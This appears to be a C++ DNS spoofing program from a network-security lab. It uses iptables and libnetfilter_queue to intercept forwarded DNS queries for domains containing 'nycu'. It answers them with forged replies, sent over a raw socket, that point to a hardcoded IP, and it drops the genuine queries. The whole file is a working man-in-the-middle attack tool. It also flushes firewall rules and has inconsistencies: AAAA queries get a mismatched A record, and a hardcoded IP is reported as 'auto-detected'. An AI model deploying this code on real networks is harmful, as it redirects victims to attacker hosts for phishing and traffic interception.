#include <iostream>
#include <cstring>
#include <arpa/inet.h>
#include <unistd.h>
#include <signal.h>
#include <sys/socket.h>

#include <ifaddrs.h>
#include <netdb.h>

#include <netinet/ip.h>
#include <netinet/udp.h>
#include <linux/netfilter.h>
#include <libnetfilter_queue/libnetfilter_queue.h>

using namespace std;

const char* TARGET_DOMAIN = "nycu"; // nycu cloudflare-dns
string SPOOF_IP ;

// Raw socket handle (global so cleanup can close it)
int raw_sock = -1;

struct dns_header {
    uint16_t id;
    uint16_t flags;
    uint16_t qdcount;
    uint16_t ancount;
    uint16_t nscount;
    uint16_t arcount;
};

uint16_t checksum(uint16_t *buf, int len) {
    unsigned long sum = 0;
    while (len > 1) { sum += *buf++; len -= 2; }
    if (len) sum += *(uint8_t*)buf;
    sum = (sum >> 16) + (sum & 0xffff);
    sum += (sum >> 16);
    return (uint16_t)(~sum);
}

// UDP checksum requires a pseudo-header
uint16_t udp_checksum(struct iphdr *ip, struct udphdr *udp, uint8_t *data, int data_len) {
    struct {
        uint32_t src, dst;
        uint8_t  zero;
        uint8_t  proto;
        uint16_t udp_len;
    } pseudo;

    pseudo.src     = ip->saddr;
    pseudo.dst     = ip->daddr;
    pseudo.zero    = 0;
    pseudo.proto   = IPPROTO_UDP;
    pseudo.udp_len = udp->len;

    int total = sizeof(pseudo) + ntohs(udp->len);
    uint8_t *buf = new uint8_t[total]();
    memcpy(buf, &pseudo, sizeof(pseudo));
    memcpy(buf + sizeof(pseudo), udp, sizeof(struct udphdr));
    memcpy(buf + sizeof(pseudo) + sizeof(struct udphdr), data, data_len);

    uint16_t result = checksum((uint16_t*)buf, total);
    delete[] buf;
    return result;
}

int get_qname_len(unsigned char* qname) {
    int i = 0;
    while (qname[i] != 0) i += qname[i] + 1;
    return i + 1;
}

string parse_qname(unsigned char* qname) {
    string name = "";
    int i = 0;
    while (qname[i] != 0) {
        int len = qname[i++];
        for (int j = 0; j < len; j++) name += qname[i++];
        name += ".";
    }
    return name;
}

void cleanup(int) {
    system("iptables -F");
    if (raw_sock >= 0) close(raw_sock);
    cout << "\n[!] Cleaned up\n";
    exit(0);
}

static int callback(struct nfq_q_handle *qh,
                    struct nfgenmsg *,
                    struct nfq_data *nfa,
                    void *) {

    uint32_t id = 0;
    struct nfqnl_msg_packet_hdr *ph = nfq_get_msg_packet_hdr(nfa);
    if (ph) id = ntohl(ph->packet_id);

    unsigned char *payload;
    int len = nfq_get_payload(nfa, &payload);

    struct iphdr   *ip  = (struct iphdr*)payload;
    if (ip->protocol != IPPROTO_UDP)
        return nfq_set_verdict(qh, id, NF_ACCEPT, 0, NULL);

    struct udphdr  *udp = (struct udphdr*)(payload + ip->ihl * 4);
    if (ntohs(udp->dest) != 53)
        return nfq_set_verdict(qh, id, NF_ACCEPT, 0, NULL);

    struct dns_header *dns =
        (struct dns_header*)(payload + ip->ihl * 4 + sizeof(struct udphdr));

    // Only handle queries (QR=0)
    if (ntohs(dns->flags) & 0x8000)
        return nfq_set_verdict(qh, id, NF_ACCEPT, 0, NULL);

    unsigned char *qname = (unsigned char*)(dns + 1);
    string domain = parse_qname(qname);

    if (domain.find(TARGET_DOMAIN) == string::npos)
        return nfq_set_verdict(qh, id, NF_ACCEPT, 0, NULL);

    uint16_t *qtype_ptr = (uint16_t*)(qname + get_qname_len(qname));
    uint16_t qtype = ntohs(*qtype_ptr);

    if (qtype != 1 && qtype != 28)
        return nfq_set_verdict(qh, id, NF_ACCEPT, 0, NULL);

    cout << "[+] Spoofing " << ((qtype==1)?"A":"AAAA") << " for: " << domain << endl;

    // ---- BUILD SPOOFED REPLY PACKET ----
    unsigned char buffer[1500] = {};

    int ip_hdr_len      = ip->ihl * 4;
    int original_dns_len = ntohs(udp->len) - sizeof(struct udphdr);

    struct iphdr   *s_ip  = (struct iphdr*)buffer;
    struct udphdr  *s_udp = (struct udphdr*)(buffer + ip_hdr_len);
    struct dns_header *s_dns =
        (struct dns_header*)(buffer + ip_hdr_len + sizeof(struct udphdr));

    // Copy original DNS question section
    memcpy(s_dns, dns, original_dns_len);

    // Fix IP header: swap src/dst so reply goes BACK to victim
    s_ip->ihl     = ip->ihl;
    s_ip->version = 4;
    s_ip->tos     = 0;
    s_ip->id      = ip->id;
    s_ip->frag_off = 0;
    s_ip->ttl     = 64;
    s_ip->protocol = IPPROTO_UDP;
    s_ip->saddr   = ip->daddr;   // 8.8.8.8  (pretend to be the real server)
    s_ip->daddr   = ip->saddr;   // victim

    // Fix UDP: swap ports
    s_udp->source = udp->dest;   // 53
    s_udp->dest   = udp->source; // victim's ephemeral port

    // Fix DNS header
    s_dns->flags   = htons(0x8180); // QR=1, AA=1, RD=1, RA=1
    s_dns->ancount = htons(1);
    s_dns->nscount = 0;
    s_dns->arcount = 0;           // drop EDNS to keep it simple

    // Append the answer record after the original question
    unsigned char *ans_ptr =
        buffer + ip_hdr_len + sizeof(struct udphdr) + original_dns_len;

    *ans_ptr++ = 0xc0; *ans_ptr++ = 0x0c; // name pointer → question
    /*
    if (qtype == 1) {  // A record
        *(uint16_t*)ans_ptr = htons(1);  ans_ptr += 2; // TYPE A
        *(uint16_t*)ans_ptr = htons(1);  ans_ptr += 2; // CLASS IN
        *(uint32_t*)ans_ptr = htonl(60); ans_ptr += 4; // TTL
        *(uint16_t*)ans_ptr = htons(4);  ans_ptr += 2; // RDLENGTH
        inet_pton(AF_INET, SPOOF_IP, ans_ptr); ans_ptr += 4;
    } else {           // AAAA record
        *(uint16_t*)ans_ptr = htons(28); ans_ptr += 2;
        *(uint16_t*)ans_ptr = htons(1);  ans_ptr += 2;
        *(uint32_t*)ans_ptr = htonl(60); ans_ptr += 4;
        *(uint16_t*)ans_ptr = htons(16); ans_ptr += 2;
        unsigned char ipv6[16] = {};
        ipv6[10] = 0xff; ipv6[11] = 0xff;
        inet_pton(AF_INET, SPOOF_IP, ipv6 + 12);
        memcpy(ans_ptr, ipv6, 16); ans_ptr += 16;
    }
    */
    
    *(uint16_t*)ans_ptr = htons(1);  ans_ptr += 2; // TYPE A
    *(uint16_t*)ans_ptr = htons(1);  ans_ptr += 2; // CLASS IN
    *(uint32_t*)ans_ptr = htonl(60); ans_ptr += 4; // TTL
    *(uint16_t*)ans_ptr = htons(4);  ans_ptr += 2; // RDLENGTH
    inet_pton(AF_INET, SPOOF_IP.c_str(), ans_ptr); ans_ptr += 4;

    int answer_len   = (qtype == 1) ? 16 : 28;
    int new_dns_len  = original_dns_len + answer_len;
    int new_udp_len  = sizeof(struct udphdr) + new_dns_len;
    int new_ip_len   = ip_hdr_len + new_udp_len;

    s_ip->tot_len = htons(new_ip_len);
    s_udp->len    = htons(new_udp_len);

    // Compute checksums
    s_ip->check  = 0;
    s_ip->check  = checksum((uint16_t*)s_ip, ip_hdr_len);

    s_udp->check = 0;
    s_udp->check = udp_checksum(s_ip, s_udp,
                                 (uint8_t*)s_dns, new_dns_len);

    // Send spoofed reply directly to victim via raw socket
    struct sockaddr_in dest{};
    dest.sin_family      = AF_INET;
    dest.sin_addr.s_addr = s_ip->daddr;

    if (sendto(raw_sock, buffer, new_ip_len, 0,
               (struct sockaddr*)&dest, sizeof(dest)) < 0) {
        perror("sendto");
    }

    // DROP the original query — do NOT forward to 8.8.8.8
    return nfq_set_verdict(qh, id, NF_DROP, 0, NULL);
}

string get_local_ip(const char* interface_name) {
    struct ifaddrs *ifaddr, *ifa;
    char host[NI_MAXHOST];

    if (getifaddrs(&ifaddr) == -1) {
        perror("getifaddrs");
        return "127.0.0.1";
    }

    // 注意：這裡是用 ifa_next 而不是 next
    for (ifa = ifaddr; ifa != NULL; ifa = ifa->ifa_next) {
        if (ifa->ifa_addr == NULL) continue;

        if (ifa->ifa_addr->sa_family == AF_INET) { // IPv4
            if (strcmp(ifa->ifa_name, interface_name) == 0) {
                getnameinfo(ifa->ifa_addr, sizeof(struct sockaddr_in),
                            host, NI_MAXHOST, NULL, 0, NI_NUMERICHOST);
                freeifaddrs(ifaddr);
                return string(host);
            }
        }
    }

    freeifaddrs(ifaddr);
    return "127.0.0.1";
}

int main() {
    signal(SIGINT, cleanup);

    // Create raw socket for injecting spoofed replies
    raw_sock = socket(AF_INET, SOCK_RAW, IPPROTO_RAW);
    if (raw_sock < 0) { perror("socket"); return 1; }

    int one = 1;
    setsockopt(raw_sock, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one));
    // --- Configuration & Firewall Setup ---
    cout << "[*] Setting up network environment..." << endl;
    
    system("echo 1 > /proc/sys/net/ipv4/ip_forward");
    system("iptables -F");
    system("iptables -I FORWARD -p udp --dport 53 -j NFQUEUE --queue-num 1");

    // Execute your external firewall script
    // Ensure firewall.sh is in the same directory and has execute permissions (chmod +x)
    int fw_status = system("sudo ./firewall.sh");
    if (fw_status == -1) {
        cout << "[!] Warning: Failed to execute firewall.sh" << endl;
    } else {
        cout << "[+] firewall.sh executed successfully." << endl;
    }
    
    // 自動偵測 enp0s3 的 IP
    string detected_ip = get_local_ip("enp0s3");
    
    // 如果 enp0s3 沒抓到，嘗試抓 enp0s8
    if (detected_ip == "127.0.0.1") {
        detected_ip = get_local_ip("enp0s8");
    }

    // 將偵測到的 IP 賦值給你的 SPOOF_IP
    // 注意：原本的 SPOOF_IP 要改成非 const 或者用另一個變數存
    SPOOF_IP = "140.113.207.227";
 
    cout << "[*] Auto-detected Attacker IP: " << SPOOF_IP << endl;

    cout << "[*] DNS Spoofing started..." << endl;

    struct nfq_handle *h = nfq_open();
    nfq_unbind_pf(h, AF_INET);
    nfq_bind_pf(h, AF_INET);

    struct nfq_q_handle *qh = nfq_create_queue(h, 1, &callback, NULL);
    nfq_set_mode(qh, NFQNL_COPY_PACKET, 0xffff);

    int fd = nfq_fd(h);
    char buf[4096];
    while (true) {
        int rv = recv(fd, buf, sizeof(buf), 0);
        if (rv >= 0) nfq_handle_packet(h, buf, rv);
    }
    return 0;
}
